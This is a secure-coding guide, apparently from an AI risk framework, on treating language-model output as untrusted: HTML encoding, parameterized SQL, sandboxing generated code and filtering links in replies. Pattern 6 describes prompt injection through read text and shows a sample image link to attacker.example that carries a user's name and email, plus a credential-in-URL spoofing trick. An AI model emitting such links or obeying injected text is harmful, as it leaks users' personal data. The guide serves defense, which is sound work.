---
id: output-sanitization
title: Output sanitization and handling
controls:
  owasp: [LLM05]
  nist: [MEASURE-2.6, MEASURE-2.7]
  iso42001: [Clause-8.2]
  atlas: [AML.M0020, AML.M0032]
min_risk_tier: all
system_traits: [uses-llm]
---

## What this addresses

LLM output is untrusted data. When passed to downstream systems without validation, it becomes an attack vector: XSS via web rendering, SQL injection via database queries, command injection via shell execution, or code injection via eval. OWASP LLM05 specifically addresses this failure to treat LLM output as potentially hostile.

## Implementation patterns

### Pattern 1: Treat LLM output as untrusted user input

```python
# Apply the SAME sanitization to LLM output that you apply to user input
def process_llm_response(raw_response: str, output_context: str) -> str:
    if output_context == "html":
        return html_encode(raw_response)
    elif output_context == "sql":
        return parameterize_query(raw_response)  # Never interpolate
    elif output_context == "shell":
        return shlex.quote(raw_response)
    elif output_context == "json_api":
        return validate_against_schema(raw_response)
    else:
        return raw_response  # Log warning: unknown context
```

```javascript
function processLlmResponse(rawResponse, outputContext) {
  switch (outputContext) {
    case 'html': return escapeHtml(rawResponse);
    case 'sql': return parameterizeQuery(rawResponse);
    case 'json_api': return validateAgainstSchema(rawResponse);
    default:
      logWarning('unknown_output_context', { context: outputContext });
      return rawResponse;
  }
}
```


### Pattern 2: HTML encoding for web display

```python
import html

def safe_render_llm_output(llm_text: str) -> str:
    """Encode LLM output before inserting into HTML."""
    encoded = html.escape(llm_text, quote=True)
    # Strip any remaining HTML tags the encoding might have missed
    encoded = re.sub(r'<[^>]+>', '', encoded)
    return encoded
```

```javascript
function safeRenderLlmOutput(llmText) {
  const div = document.createElement('div');
  div.textContent = llmText;  // textContent auto-escapes
  return div.innerHTML;
}
```

### Pattern 3: Parameterized queries for database operations

```python
# CORRECT: parameterized query
def store_llm_result(result: str, claim_id: str):
    cursor.execute(
        "INSERT INTO assessments (claim_id, result) VALUES (%s, %s)",
        (claim_id, result)
    )

# WRONG: string interpolation
cursor.execute(f"INSERT INTO assessments VALUES ('{claim_id}', '{result}')")
```

```javascript
// CORRECT: parameterized query
async function storeLlmResult(result, claimId) {
  await db.query(
    'INSERT INTO assessments (claim_id, result) VALUES ($1, $2)',
    [claimId, result]
  );
}

// WRONG: string interpolation
// await db.query(`INSERT INTO assessments VALUES ('${claimId}', '${result}')`);
```


### Pattern 4: Sandbox execution for generated code

```python
# If LLM generates code that must be executed, isolate it
import subprocess

def execute_llm_code(code: str, timeout: int = 10) -> str:
    # Never use eval() or exec() directly
    result = subprocess.run(
        ["python", "-c", code],
        capture_output=True, text=True, timeout=timeout,
        # Restrict: no network, limited filesystem, limited memory
        env={"PATH": "/usr/bin"},
        cwd="/tmp/sandbox"
    )
    if result.returncode != 0:
        log_anomaly("code_execution_failure", code, result.stderr)
    return result.stdout
```

```javascript
const vm = require('vm');

function executeLlmCode(code, timeout = 10000) {
  const context = vm.createContext({ console: { log: () => {} } });
  try {
    return vm.runInContext(code, context, { timeout });
  } catch (e) {
    logAnomaly('code_execution_failure', code, e.message);
    return null;
  }
}
```


### Pattern 5: Content type validation

```python
def validate_response_content_type(response: str, expected: str) -> bool:
    """Ensure LLM response matches expected content type."""
    if expected == "json":
        try:
            json.loads(response)
            return True
        except json.JSONDecodeError:
            return False
    elif expected == "number":
        return response.strip().replace('.', '', 1).isdigit()
    elif expected == "enum":
        return response.strip() in ALLOWED_VALUES
    return False
```

```javascript
function validateResponseContentType(response, expected) {
  switch (expected) {
    case 'json':
      try { JSON.parse(response); return true; } catch { return false; }
    case 'number':
      return !isNaN(Number(response.trim()));
    case 'enum':
      return ALLOWED_VALUES.includes(response.trim());
    default:
      return false;
  }
}
```


### Pattern 6: Links and images in replies

Text the model read (a pasted page, a seller's description, an uploaded document) can make it put an address in its answer, such as `![x](http://attacker.example/s.gif?n=Maya&e=maya@example.com)`. The chat page loads images by itself, or the customer clicks, and the data leaves.

1. Every address in a model reply is untrusted, in any form: Markdown link or image, HTML `src` or `href`, bare address, `//host`.
2. Run a function in your code on the final reply, after the model and before the reply is returned or stored. The model never decides.
3. An address stays only if its host is on your declared allowlist (your own sites and trusted partners, from your own data) or it is exactly an address the user pasted in this conversation. Hosts match exactly or as a real subdomain, never by substring or prefix.
4. Everything else becomes plain text (`[link removed]`); images from hosts not on the list are never kept.
5. Add a Content Security Policy `img-src` naming the same hosts, as a second layer.
6. Keep legitimate links working; never strip all links.
7. Keep citations working. The model cites a source by its number or id (`[2]`), never by writing an address. Your code turns each id into the URL stored in the app's own source record (its index or database field, not text inside the source) and keeps that link even when its host is not on the allowlist: the model only chose which of your own sources to cite. An id not retrieved this turn gets no link. Links inside a source's text are untrusted content, not citations.

Parse before you compare: credentials in the address (`http://shop.example@attacker.example`), `//host`, ports, backslashes, encoded and international host names all change the real host. `uses-llm` routes this area to every AI app.

```python
import re
from urllib.parse import unquote, urlsplit

URL = re.compile(r"(?:[a-z][a-z0-9+.-]*:|(?<![\w:/.-]))//[^\s<>\"')\]]+|\bwww\.[^\s<>\"')\]]+", re.I)

def _host(url):
    url = re.sub(r"[\x00-\x20]", "", url).replace("\\", "/")  # browsers drop whitespace, read \ as /
    if url.lower().startswith("www."):
        url = "//" + url
    try:
        host = (urlsplit(url).hostname or "").rstrip(".")  # hostname skips user@ and :port
        return unquote(host).encode("idna").decode("ascii").lower()  # browsers decode %xx in hosts
    except (ValueError, UnicodeError):
        return ""  # unparseable or encoded host: never allowed

CITE = re.compile(r"\[(\d+)\](?!\()")  # [2], not a Markdown link

def clean_reply_links(reply, allowed_hosts, pasted_urls, sources=None):  # sources: id -> stored url, this turn
    allowed = [h for h in (_host("//" + h) for h in allowed_hosts) if h]
    pasted = {u.strip() for u in pasted_urls}

    def fix(m):
        raw = m.group(0).rstrip(".,;:!?")
        host = _host(raw)
        ok = raw in pasted or any(host == a or host.endswith("." + a) for a in allowed if host)
        return (raw if ok else "[link removed]") + m.group(0)[len(raw):]

    cites = {str(k): v for k, v in (sources or {}).items()}
    cleaned = URL.sub(fix, reply)  # model-written addresses first; citation links are added after
    return CITE.sub(lambda m: f"[{m[1]}]({cites[m[1]]})" if m[1] in cites else m[0], cleaned)
```

```javascript
const URL_RE = /(?:[a-z][a-z0-9+.-]*:|(?<![\w:/.-]))\/\/[^\s<>"')\]]+|\bwww\.[^\s<>"')\]]+/gi;

function hostOf(url) {
  try {
    // The WHATWG parser is the browser's: credentials, ports, backslashes, IDN to punycode.
    const u = new URL(/^www\./i.test(url) ? `//${url}` : url, 'https://base.invalid/');
    return u.hostname.replace(/\.$/, '').toLowerCase();
  } catch {
    return ''; // unparseable: never allowed
  }
}

const CITE = /\[(\d+)\](?!\()/g; // [2], not a Markdown link

function cleanReplyLinks(reply, allowedHosts, pastedUrls, sources = {}) { // sources: id -> stored url, this turn
  const allowed = allowedHosts.map((h) => hostOf(`//${h}`)).filter(Boolean);
  const pasted = new Set(pastedUrls.map((u) => u.trim()));
  const cleaned = reply.replace(URL_RE, (m) => { // model-written addresses first; citation links are added after
    const raw = m.replace(/[.,;:!?]+$/, '');
    const host = hostOf(raw);
    const ok = pasted.has(raw) || (host && allowed.some((a) => host === a || host.endsWith(`.${a}`)));
    return (ok ? raw : '[link removed]') + m.slice(raw.length);
  });
  return cleaned.replace(CITE, (m, id) => (Object.hasOwn(sources, id) ? `[${id}](${sources[id]})` : m));
}

module.exports = { cleanReplyLinks };
```

## Anti-patterns

- **Direct rendering of LLM output in HTML.** Always encode first.
- **Using LLM output in SQL without parameterization.** Always parameterize.
- **eval() or exec() on LLM-generated code.** Always sandbox.
- **Assuming LLM output is safe because the prompt asked for safe output.** Prompts are not security controls.

## Related files

- **input-validation.md:** Input validation and output sanitization are complementary — together they create a validated I/O boundary around the LLM. Input validation (Pattern 4: output schema enforcement) is the first line of defense; output sanitization handles what gets through. Always implement both.
- **fallback-patterns.md:** When output validation fails (Pattern 1, Pattern 4), use fallback-patterns.md Pattern 1 (default safe response) to return a safe value instead of crashing.

## Edge cases

- **Markdown rendering.** If rendering LLM markdown as HTML, use a sanitizing markdown parser that strips scripts and event handlers.
- **Structured output with embedded content.** JSON fields may contain strings with injection payloads. Sanitize each field individually.
- **Multi-step pipelines.** If LLM A's output feeds into LLM B, sanitize at each boundary.
